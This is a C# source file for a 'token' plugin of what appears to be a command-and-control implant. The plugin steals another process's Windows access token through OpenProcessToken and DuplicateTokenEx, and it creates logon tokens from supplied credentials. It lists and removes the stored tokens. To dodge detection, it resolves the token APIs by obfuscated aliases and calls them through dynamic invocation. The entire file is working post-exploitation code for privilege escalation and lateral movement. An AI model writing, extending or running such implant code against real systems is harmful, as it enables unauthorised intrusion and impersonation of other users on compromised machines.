using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using Microsoft.Win32.SafeHandles;
using System.Runtime.InteropServices;
using System.Text.Json;
using System.Diagnostics;
using System.Security.Principal;
using Invoker.Dynamic;

namespace Agent
{
    public class Plugin : IPlugin
    {
        public string Name => "token";
        private IMessageManager messageManager { get; set; }
        private ITokenManager tokenManager { get; set; }
        private delegate bool logonUsrDelegate(string lpszUserName, string lpszDomain, string lpszPassword, Native.LogonType dwLogonType, Native.LogonProvider dwLogonProvider, out SafeAccessTokenHandle phToken, out object obj, out object obj2, out object obj3, out object obj4);
        private delegate bool openProcTokenDelegate(IntPtr ProcessHandle, uint desiredAccess, out SafeAccessTokenHandle TokenHandle);
        private delegate bool dupeTokenDelegate(IntPtr hExistingToken, uint dwDesiredAccess, IntPtr lpTokenAttributes, uint ImpersonationLevel, Native.TOKEN_TYPE TokenType, out SafeAccessTokenHandle phNewToken);
        private delegate bool closeHandleDelegate(IntPtr hObject);
        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
            this.tokenManager = tokenManager;
        }

        public Task Execute(ServerJob job)
        {
            if (!OperatingSystem.IsWindows())
            {
                messageManager.WriteError(job.task.id, "Token operations are only supported on Windows.", "unsupported_platform");
                return Task.CompletedTask;
            }

            Dictionary<string, string> args = Misc.ConvertJsonStringToDict(job.task.parameters);
            if (!args.TryGetValue("action", out var action) || string.IsNullOrWhiteSpace(action))
            {
                messageManager.WriteError(job.task.id, "Failed: No action specified.", "invalid_arguments");
                return Task.CompletedTask;
            }

            switch (action.ToLowerInvariant())
            {
                case "steal":
                    StealToken(job, args);
                    break;
                case "make":
                    MakeToken(job);
                    break;
                case "list":
                    ListTokens(job);
                    break;
                case "remove":
                    RemoveToken(job, args);
                    break;
                default:
                    messageManager.WriteError(job.task.id, "Failed: Invalid action specified.", "invalid_action");
                    break;
            }

            return Task.CompletedTask;
        }

        private void ListTokens(ServerJob job)
        {
            messageManager.AddTaskResponse(tokenManager.List(job));
            messageManager.CompleteJob(job.task.id);
        }

        private void RemoveToken(ServerJob job, Dictionary<string, string> args)
        {
            if (!args.TryGetValue("token_id", out var rawId) && !args.TryGetValue("id", out rawId))
            {
                messageManager.WriteError(job.task.id, "Failed: no token_id specified.", "invalid_arguments");
                return;
            }

            if (string.IsNullOrWhiteSpace(rawId) || !int.TryParse(rawId, out int tokenId) || tokenId <= 0)
            {
                messageManager.WriteError(job.task.id, $"Failed: invalid token_id '{rawId}'.", "invalid_arguments");
                return;
            }

            TokenTaskResponse response = this.tokenManager.RemoveToken(tokenId, job.task.id);
            messageManager.AddTaskResponse(response);
        }
        [System.Runtime.Versioning.SupportedOSPlatform("windows")]
        private void MakeToken(ServerJob job)
        {
            CreateToken? tokenOptions;
            try
            {
                tokenOptions = JsonSerializer.Deserialize(job.task.parameters, CreateTokenJsonContext.Default.CreateToken);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to parse token options: {e.Message}", "invalid_arguments");
                return;
            }

            if (tokenOptions is null)
            {
                messageManager.WriteError(job.task.id, "Failed: Invalid token options.", "invalid_arguments");
                return;
            }

            SafeAccessTokenHandle? hToken = null;
            bool ownershipTransferred = false;
            try
            {
                if (!Native.LogonUser(
                    tokenOptions.username,
                    tokenOptions.domain,
                    tokenOptions.password,
                    tokenOptions.netOnly ? Native.LogonType.LOGON32_LOGON_NEW_CREDENTIALS : Native.LogonType.LOGON32_LOGON_INTERACTIVE,
                    Native.LogonProvider.LOGON32_PROVIDER_DEFAULT,
                    out hToken
                    ))
                {
                    messageManager.WriteError(job.task.id, $"Failed: {Marshal.GetLastWin32Error()}", "logon_user_error");
                    return;
                }

                tokenOptions.action = "make";
                tokenOptions.process_id = 0;
                TokenTaskResponse response = this.tokenManager.AddToken(hToken, tokenOptions, job.task.id);
                ownershipTransferred = !string.Equals(response.status, "error", StringComparison.OrdinalIgnoreCase);
                if (ownershipTransferred)
                {
                    string identity = string.IsNullOrWhiteSpace(tokenOptions.domain)
                        ? tokenOptions.username
                        : $"{tokenOptions.domain}\\{tokenOptions.username}";
                    response.process_response = MessageManagerExtensions.CreateEventMap(
                        "ac",
                        $"LogonUser {identity} (netOnly={tokenOptions.netOnly})");
                }
                messageManager.AddTaskResponse(response);
                return;
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed: {e.Message}", "token_make_error");
            }
            finally
            {
                if (!ownershipTransferred)
                {
                    hToken?.Dispose();
                }
            }
        }
        [System.Runtime.Versioning.SupportedOSPlatform("windows")]
        private void StealToken(ServerJob job, Dictionary<string, string> args)
        {
            if (!args.TryGetValue("pid", out var pidStr) || string.IsNullOrWhiteSpace(pidStr))
            {
                messageManager.WriteError(job.task.id, "Failed: no pid specified.", "invalid_arguments");
                return;
            }

            if (!int.TryParse(pidStr, out var pid))
            {
                messageManager.WriteError(job.task.id, $"Failed: invalid pid '{pidStr}'.", "invalid_arguments");
                return;
            }

            if (!Resolver.TryResolveFuncs(new List<string> { "opt", "dte" }, "aa32", out var err))
            {
                messageManager.WriteError(job.task.id, err ?? "Failed to resolve advapi32 functions.", "resolver_error");
                return;
            }

            SafeAccessTokenHandle? hToken = null;
            SafeAccessTokenHandle? dupHandle = null;
            bool dupOwnershipTransferred = false;
            try
            {
                using var proc = Process.GetProcessById(pid);
                hToken = new SafeAccessTokenHandle();
                dupHandle = new SafeAccessTokenHandle();

                object[] optParams = new object[] { proc.Handle, (uint)TokenAccessLevels.MaximumAllowed, hToken };

                bool result = Generic.InvokeFunc<bool>(Resolver.GetFunc("opt"), typeof(openProcTokenDelegate), ref optParams);
                hToken = (SafeAccessTokenHandle)optParams[2];

                if (!result || hToken.IsInvalid)
                {
                    messageManager.WriteError(job.task.id, $"Failed: {Marshal.GetLastWin32Error()}", "open_process_token_error");
                    return;
                }

                object[] dtParams = new object[] { hToken.DangerousGetHandle(), (uint)TokenAccessLevels.MaximumAllowed, IntPtr.Zero, (uint)TokenImpersonationLevel.Impersonation, Native.TOKEN_TYPE.TokenImpersonation, dupHandle };

                result = Generic.InvokeFunc<bool>(Resolver.GetFunc("dte"), typeof(dupeTokenDelegate), ref dtParams);
                dupHandle = (SafeAccessTokenHandle)dtParams[5];

                if (!result || dupHandle.IsInvalid)
                {
                    messageManager.WriteError(job.task.id, $"Failed: {Marshal.GetLastWin32Error()}", "duplicate_token_error");
                    return;
                }

                string? resolvedUser = TryResolveTokenUser(dupHandle);
                CreateToken tokenOptions = new CreateToken
                {
                    name = $"Process {proc.Id} (Duplicated)",
                    username = string.IsNullOrWhiteSpace(resolvedUser) ? proc.Id.ToString() : resolvedUser,
                    domain = string.IsNullOrWhiteSpace(resolvedUser) ? "stolen" : string.Empty,
                    action = "steal",
                    process_id = proc.Id,
                };
                TokenTaskResponse response = this.tokenManager.AddToken(dupHandle, tokenOptions, job.task.id);
                dupOwnershipTransferred = !string.Equals(response.status, "error", StringComparison.OrdinalIgnoreCase);
                if (dupOwnershipTransferred)
                {
                    response.process_response = MessageManagerExtensions.CreateEventMap(
                        "ac",
                        $"OpenProcessToken / DuplicateTokenEx PID {proc.Id}");
                }

                messageManager.AddTaskResponse(response);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed: {e.Message}", "token_steal_error");
            }
            finally
            {
                hToken?.Dispose();
                if (!dupOwnershipTransferred)
                {
                    dupHandle?.Dispose();
                }
            }
        }

        [System.Runtime.Versioning.SupportedOSPlatform("windows")]
        private static string? TryResolveTokenUser(SafeAccessTokenHandle tokenHandle)
        {
            bool addedRef = false;
            try
            {
                tokenHandle.DangerousAddRef(ref addedRef);
                using var identity = new WindowsIdentity(tokenHandle.DangerousGetHandle());
                return identity.Name;
            }
            catch
            {
                return null;
            }
            finally
            {
                if (addedRef)
                {
                    tokenHandle.DangerousRelease();
                }
            }
        }
    }
}